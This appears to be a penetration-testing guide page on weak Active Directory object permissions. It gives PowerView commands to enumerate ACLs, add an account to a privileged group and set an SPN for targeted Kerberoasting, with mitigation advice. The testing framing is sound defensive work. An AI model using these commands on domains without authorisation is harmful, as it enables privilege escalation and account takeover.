[Home](../README.md) / [Active Directory](README.md) / Active Directory: Permissions

# Weak object permissions (ACL)

| Reference | Details |
|---|---|
| **Summary** | A user holds rights over other accounts, groups or computers. |
| **Impact** | Password resets, new group members and paths to domain administrator. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-732](https://cwe.mitre.org/data/definitions/732.html), [CWE-269](https://cwe.mitre.org/data/definitions/269.html) |
| **Tools** | BloodHound, PowerView |
| **Remediation** | Review delegated rights and remove those that are not needed. |
| **Practice** | 3 step-by-step tests |

## Important rights

| Right | What it allows |
|---|---|
| `GenericAll` | Full control |
| `GenericWrite` | Change attributes, such as an SPN |
| `WriteDacl` | Give yourself more rights |
| `WriteOwner` | Become the owner |
| `ForceChangePassword` | Reset a password without knowing it |
| `AddMember`, `AddSelf` | Change group members |
| `AllExtendedRights` | Password reset and more |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Find weak rights</b></summary>

**Goal:** List what an account you control can change.

**Method:** Start from your own account, then repeat for each new account.

**Steps**

1. Get the SID of the account and search for its rights:

```powershell
Import-Module .\PowerView.ps1
$sid = Convert-NameToSid USER
Get-DomainObjectACL -ResolveGUIDs -Identity * | Where-Object { $_.SecurityIdentifier -eq $sid }
```

2. Check the rights of its groups as well.
3. In BloodHound, open the user and read **Outbound Object Control**.
4. Write down the path before you change anything.

</details>

<details>
<summary><b>Test 2: Prove a right over a group</b></summary>

**Goal:** Show that a user can join a privileged group.

**Method:** Add a test account, check it and remove it.

**Steps**

1. Get approval and note the current members.
2. Add the account:

```powershell
Add-DomainGroupMember -Identity "GROUP" -Members "TEST_USER" -Verbose
Get-DomainGroupMember -Identity "GROUP" | Select MemberName
```

3. Remove it and check again:

```powershell
Remove-DomainGroupMember -Identity "GROUP" -Members "TEST_USER" -Verbose
```

</details>

<details>
<summary><b>Test 3: Prove a right over a user</b></summary>

**Goal:** Show control over an account without changing its password.

**Method:** With `GenericWrite`, add a temporary SPN and request a ticket. This is targeted Kerberoasting.

**Steps**

1. Add the SPN:

```powershell
Set-DomainObject -Identity TARGET_USER -Set @{serviceprincipalname='test/ACLTEST'} -Verbose
```

2. Request a ticket as shown in [Kerberoasting](08-kerberoasting.md).
3. Remove the SPN. Do not use this if the account already has one, because it is cleared:

```powershell
Set-DomainObject -Identity TARGET_USER -Clear serviceprincipalname -Verbose
```

4. Avoid password resets on real accounts. The old password cannot be restored by the tester.

</details>

## Mitigation

- Review rights with BloodHound at regular times.
- Delegate to groups with a clear owner, not to single users.
- Alert on event 5136 for changes to objects, and on group changes.

---

Previous: [Kerberos delegation](10-kerberos-delegation.md) | Next: [DCSync](12-dcsync.md)
